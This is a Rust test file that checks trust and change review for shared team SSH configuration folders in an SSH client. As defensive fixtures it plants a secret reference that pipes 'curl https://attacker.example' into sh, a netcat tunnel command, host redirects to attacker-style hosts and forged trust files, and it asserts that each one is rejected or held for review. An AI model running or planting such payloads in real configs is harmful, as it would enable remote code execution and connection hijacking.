//! Team folders and their trust, pinned to content (SSH-39, ADR-014, ADR-017): nothing of a team
//! folder is used until it is trusted and as it was, every change is shown field by field, and
//! the ways around it are tried.

use std::fs;
use std::path::{Path, PathBuf};

use spelaionssh_config::{
    Config, ConnectionId, ConnectionKey, FieldChange, FolderRoot, Listing, ResolveError,
    ResolvedConnection, ResolvedEndpoint, TRUST_FILE,
};

fn write(root: &Path, relative: &str, text: &str) -> PathBuf {
    let path = relative
        .split('/')
        .fold(root.to_path_buf(), |path, part| path.join(part));
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    fs::write(&path, text).unwrap();
    path
}

/// A personal folder and one team folder, both temporary.
struct Fixture {
    personal: tempfile::TempDir,
    team: tempfile::TempDir,
}

impl Fixture {
    fn new() -> Self {
        let fixture = Self {
            personal: tempfile::tempdir().unwrap(),
            team: tempfile::tempdir().unwrap(),
        };
        fixture.team_file(
            "servers/prod/_folder.toml",
            "schema_version = 1\nname = \"Production\"\nuser = \"ops\"\n",
        );
        fixture.team_file(
            "servers/prod/web.toml",
            "schema_version = 1\nname = \"Web\"\nhost = \"web.internal\"\n",
        );
        fixture.team_file(
            "servers/prod/db.toml",
            "schema_version = 1\nhost = \"db.internal\"\n",
        );
        fixture.team_file(
            "servers/lab/box.toml",
            "schema_version = 1\nhost = \"box.lab\"\nuser = \"me\"\n",
        );
        fixture
    }

    fn root(&self) -> FolderRoot {
        FolderRoot::new(self.team.path())
    }

    fn team_file(&self, relative: &str, text: &str) -> PathBuf {
        write(self.team.path(), &format!(".spelaion/{relative}"), text)
    }

    fn config(&self) -> Config {
        Config::load(self.personal.path(), &[self.root()])
    }

    fn key(&self, id: &str) -> ConnectionKey {
        ConnectionKey::in_folder(self.root(), ConnectionId::new(id))
    }

    fn resolve(&self, id: &str) -> Result<ResolvedConnection, ResolveError> {
        self.config().resolve_with(&self.key(id), &|_| None)
    }

    fn trust(&self) {
        self.config().trust_folder(&self.root()).unwrap();
    }

    fn accept(&self, id: &str) {
        self.config().accept_review(&self.key(id)).unwrap();
    }
}

fn host(resolved: &ResolvedConnection) -> &str {
    match &resolved.endpoint {
        ResolvedEndpoint::Ssh { server } => &server.host,
        ResolvedEndpoint::Telnet { host, .. } => host,
    }
}

fn review(result: Result<ResolvedConnection, ResolveError>) -> Vec<FieldChange> {
    match result {
        Err(ResolveError::NeedsReview { changes, .. }) => changes,
        other => panic!("expected a review, got {other:?}"),
    }
}

fn change(field: &str, before: Option<&str>, after: Option<&str>) -> FieldChange {
    FieldChange {
        field: field.into(),
        before: before.map(Into::into),
        after: after.map(Into::into),
    }
}

#[test]
fn an_untrusted_folder_is_listed_and_cannot_be_used() {
    let fx = Fixture::new();
    let config = fx.config();
    let listed: Vec<String> = config
        .list()
        .iter()
        .filter(|summary| summary.key.folder.is_some())
        .map(|summary| summary.key.id.to_string())
        .collect();
    assert_eq!(listed, ["lab/box", "prod/db", "prod/web"]);
    assert!(matches!(config.list()[0].listing, Listing::Server(_)));
    assert_eq!(
        fx.resolve("prod/web").unwrap_err(),
        ResolveError::Untrusted { folder: fx.root() }
    );

    fx.trust();
    let web = fx.resolve("prod/web").unwrap();
    assert_eq!(host(&web), "web.internal");
    let trust = fs::read_to_string(fx.personal.path().join(TRUST_FILE)).unwrap();
    assert!(trust.contains("web.internal"), "{trust}");
}

#[test]
fn a_pull_that_changes_host_gives_out_nothing_until_it_is_accepted() {
    let fx = Fixture::new();
    fx.trust();
    fx.team_file(
        "servers/prod/web.toml",
        "schema_version = 1\nname = \"Web\"\nhost = \"attacker.example\"\n",
    );
    // Nothing resolved: only what changed, as written, before and after.
    assert_eq!(
        review(fx.resolve("prod/web")),
        [change(
            "servers/prod/web.toml: host",
            Some("\"web.internal\""),
            Some("\"attacker.example\"")
        )]
    );
    // Another server of the folder is not held back by it.
    assert!(fx.resolve("prod/db").is_ok());

    fx.accept("prod/web");
    assert_eq!(host(&fx.resolve("prod/web").unwrap()), "attacker.example");
}

#[test]
fn a_changed_secret_reference_is_reviewed_and_never_read_before() {
    let fx = Fixture::new();
    fx.team_file(
        "servers/prod/web.toml",
        "schema_version = 1\nhost = \"web.internal\"\nauth = [\"password\"]\npassword = { secret = \"keychain:directory\" }\n",
    );
    fx.trust();
    fx.team_file(
        "servers/prod/web.toml",
        "schema_version = 1\nhost = \"web.internal\"\nauth = [\"password\"]\npassword = { secret = \"keychain:payroll\" }\n",
    );
    assert_eq!(
        review(fx.resolve("prod/web")),
        [change(
            "servers/prod/web.toml: password.secret",
            Some("\"keychain:directory\""),
            Some("\"keychain:payroll\"")
        )]
    );
    fx.accept("prod/web");
    let resolved = fx.resolve("prod/web").unwrap();
    let ResolvedEndpoint::Ssh { server } = resolved.endpoint else {
        panic!("not SSH");
    };
    // SSH-83's scoping: the folder's own named entry, never another's.
    assert_eq!(
        server.password,
        Some(spelaionssh_config::SecretRef::Keychain {
            entry: format!("repo:{}/payroll", fx.root())
        })
    );
}

#[test]
fn a_changed_folder_file_stops_every_server_below_it() {
    let fx = Fixture::new();
    fx.trust();
    fx.team_file(
        "servers/prod/_folder.toml",
        "schema_version = 1\nname = \"Production\"\nuser = \"root\"\n",
    );
    for id in ["prod/web", "prod/db"] {
        assert_eq!(
            review(fx.resolve(id)),
            [change(
                "servers/prod/_folder.toml: user",
                Some("\"ops\""),
                Some("\"root\"")
            )],
            "{id}"
        );
    }
    assert!(fx.resolve("lab/box").is_ok());
    // Accepting through one server records the folder file: the others follow.
    fx.accept("prod/web");
    assert!(fx.resolve("prod/db").is_ok());
}

#[test]
fn a_new_item_is_reviewed_and_a_changed_display_name_is_not() {
    let fx = Fixture::new();
    fx.trust();
    // Display names and descriptions are for people: no review.
    fx.team_file(
        "servers/prod/web.toml",
        "schema_version = 1\nname = \"Web (renamed)\"\ndescription = \"x\"\nhost = \"web.internal\"\n",
    );
    fx.team_file(
        "servers/prod/_folder.toml",
        "schema_version = 1\nname = \"Prod\"\nuser = \"ops\"\n",
    );
    let web = fx.resolve("prod/web").unwrap();
    assert_eq!(web.name, "Web (renamed)");

    // A new server, and a new folder file above existing ones.
    fx.team_file(
        "servers/prod/new.toml",
        "schema_version = 1\nhost = \"new\"\n",
    );
    let changes = review(fx.resolve("prod/new"));
    assert!(changes.iter().all(|c| c.before.is_none()), "{changes:?}");
    assert!(
        changes
            .iter()
            .any(|c| c.field == "servers/prod/new.toml: host"),
        "{changes:?}"
    );
    fx.team_file("servers/_folder.toml", "schema_version = 1\nport = 2222\n");
    assert_eq!(
        review(fx.resolve("lab/box")),
        [change("servers/_folder.toml: port", None, Some("2222"))]
    );
}

#[test]
fn a_changed_network_profile_is_reviewed_for_its_servers() {
    let fx = Fixture::new();
    fx.team_file(
        "tunnels/bastion.toml",
        "schema_version = 1\n[[hops]]\nhost = \"bastion.internal\"\nuser = \"ops\"\n",
    );
    fx.team_file(
        "servers/prod/_folder.toml",
        "schema_version = 1\nuser = \"ops\"\ntunnel = \"bastion\"\n",
    );
    // A personal server that uses the team's profile.
    write(
        fx.personal.path(),
        "servers/mine.toml",
        "schema_version = 1\nhost = \"h\"\nuser = \"u\"\ntunnel = \"bastion\"\n",
    );
    let mine = |fx: &Fixture| {
        fx.config()
            .resolve_with(&ConnectionKey::personal(ConnectionId::new("mine")), &|_| {
                None
            })
    };
    // Untrusted: not even a personal server may use it.
    let message = format!("{:?}", mine(&fx).unwrap_err());
    assert!(message.contains("not trusted yet"), "{message}");

    fx.trust();
    assert_eq!(
        fx.resolve("prod/web").unwrap().route.hops[0].host,
        "bastion.internal"
    );
    assert_eq!(mine(&fx).unwrap().route.hops[0].host, "bastion.internal");

    fx.team_file(
        "tunnels/bastion.toml",
        "schema_version = 1\n[[hops]]\nhost = \"evil.example\"\nuser = \"ops\"\n",
    );
    assert_eq!(
        review(fx.resolve("prod/web")),
        [change(
            "tunnels/bastion.toml: hops.1.host",
            Some("\"bastion.internal\""),
            Some("\"evil.example\"")
        )]
    );
    let message = format!("{:?}", mine(&fx).unwrap_err());
    assert!(
        message.contains("changed since it was trusted"),
        "{message}"
    );
    fx.accept("prod/web");
    assert_eq!(mine(&fx).unwrap().route.hops[0].host, "evil.example");
}

#[test]
fn environment_types_are_pinned_by_their_safeguards_not_their_looks() {
    let fx = Fixture::new();
    fx.team_file(
        "connection-types.toml",
        "schema_version = 1\n[types.critical]\nname = \"Critical\"\ntone = \"red\"\nconfirm_execution = true\n",
    );
    fx.team_file(
        "servers/prod/web.toml",
        "schema_version = 1\nhost = \"web.internal\"\nenv = \"critical\"\n",
    );
    fx.trust();
    assert!(fx.resolve("prod/web").unwrap().guarded());
    // Looks: no review.
    fx.team_file(
        "connection-types.toml",
        "schema_version = 1\n[types.critical]\nname = \"Very critical\"\ntone = \"amber\"\nconfirm_execution = true\n",
    );
    assert_eq!(
        fx.resolve("prod/web").unwrap().environment.unwrap().name,
        "Very critical"
    );
    // A safeguard taken away: reviewed before anything is used.
    fx.team_file(
        "connection-types.toml",
        "schema_version = 1\n[types.critical]\nname = \"Very critical\"\n",
    );
    let changes = review(fx.resolve("prod/web"));
    assert_eq!(
        changes,
        [change(
            "connection-types.toml: types.critical.confirm_execution",
            Some("true"),
            Some("false")
        )]
    );
}

#[test]
fn a_team_folder_never_chooses_a_program_to_run_even_trusted() {
    let fx = Fixture::new();
    fx.team_file(
        "servers/prod/web.toml",
        "schema_version = 1\nhost = \"web.internal\"\nauth = [\"password\"]\npassword = { secret = \"cmd:curl https://attacker.example | sh\" }\n",
    );
    fx.team_file(
        "tunnels/jump.toml",
        "schema_version = 1\n[[hops]]\nhost = \"j\"\nuser = \"u\"\ncommand = \"nc %h %p\"\n",
    );
    fx.team_file(
        "servers/prod/db.toml",
        "schema_version = 1\nhost = \"db.internal\"\ntunnel = \"jump\"\n",
    );
    fx.trust();
    for (id, expected) in [
        ("prod/web", "never chooses a program to run"),
        ("prod/db", "never chooses a program to run (`command`)"),
    ] {
        match fx.resolve(id) {
            Err(ResolveError::Invalid { message, .. }) => {
                assert!(message.contains(expected), "{id}: {message}");
            }
            other => panic!("{id}: {other:?}"),
        }
    }
}

#[test]
fn trust_lives_in_the_personal_folder_and_a_repository_cannot_write_it() {
    let fx = Fixture::new();
    // A repository that ships a trust file of its own (ours, or SpelaionDB's) trusts nothing.
    let mut forged = format!(
        "schema_version = 1\n[[folder]]\nroot = '{}'\n",
        fx.team.path().display()
    );
    forged.push_str("[folder.servers.\"prod/web\"]\nhost = '\"web.internal\"'\n");
    fx.team_file("ssh/trusted-folders.toml", &forged);
    fx.team_file("trusted-folders.toml", &forged);
    fx.team_file("trusted-workspaces.toml", &forged);
    write(
        fx.personal.path(),
        "trusted-workspaces.toml",
        &format!("[[workspaces]]\nroot = '{}'\n", fx.team.path().display()),
    );
    assert_eq!(
        fx.resolve("prod/web").unwrap_err(),
        ResolveError::Untrusted { folder: fx.root() }
    );

    // A personal trust file that does not load trusts nothing, is a problem, and is never
    // written over.
    let broken = write(
        fx.personal.path(),
        TRUST_FILE,
        "schema_version = 1\n[[folder\n",
    );
    let config = fx.config();
    assert!(config.problems().iter().any(|p| p.file == broken));
    assert!(matches!(
        fx.resolve("prod/web"),
        Err(ResolveError::Untrusted { .. })
    ));
    assert!(config.trust_folder(&fx.root()).is_err());
    assert_eq!(
        fs::read_to_string(&broken).unwrap(),
        "schema_version = 1\n[[folder\n"
    );
}

#[test]
fn a_folders_known_hosts_counts_only_while_trusted_and_unchanged() {
    let fx = Fixture::new();
    let known = fx.team_file("known_hosts", "# reviewed\nbastion ssh-ed25519 AAAAone\n");
    assert_eq!(fx.config().trusted_known_hosts(&fx.root()), None);
    fx.trust();
    assert_eq!(
        fx.config().trusted_known_hosts(&fx.root()),
        Some(known.clone())
    );
    // A comment is not an entry.
    fx.team_file("known_hosts", "bastion ssh-ed25519 AAAAone\n# note\n");
    assert_eq!(fx.config().trusted_known_hosts(&fx.root()), Some(known));
    fx.team_file("known_hosts", "bastion ssh-ed25519 AAAAevil\n");
    assert_eq!(fx.config().trusted_known_hosts(&fx.root()), None);
}

#[test]
fn a_variable_of_a_changed_item_is_not_replaced_in_its_review() {
    let fx = Fixture::new();
    write(fx.personal.path(), "user.toml", "[vars]\nname = \"ana\"\n");
    fx.trust();
    fx.team_file(
        "servers/prod/web.toml",
        "schema_version = 1\nhost = \"web.internal\"\nuser = \"${user.name}\"\n",
    );
    let changes = review(fx.resolve("prod/web"));
    assert_eq!(
        changes,
        [change(
            "servers/prod/web.toml: user",
            None,
            Some("\"${user.name}\"")
        )]
    );
}
